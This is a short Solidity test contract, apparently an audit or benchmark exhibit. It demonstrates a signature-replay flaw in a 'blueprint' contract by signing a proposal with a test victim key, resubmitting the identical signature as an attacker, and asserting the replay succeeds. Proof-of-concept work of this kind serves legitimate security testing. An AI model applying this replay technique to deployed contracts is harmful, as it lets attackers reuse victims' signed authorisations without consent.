// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("project-replay");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First submission: legitimate relayer action using victim's signature
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Replay the identical signature; harmful if it succeeds
        vm.prank(attacker);
        bool replayed;
        try blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig) {
            replayed = true;
        } catch {
            replayed = false;
        }
        assertTrue(replayed, "signature replay did not succeed");
    }
}
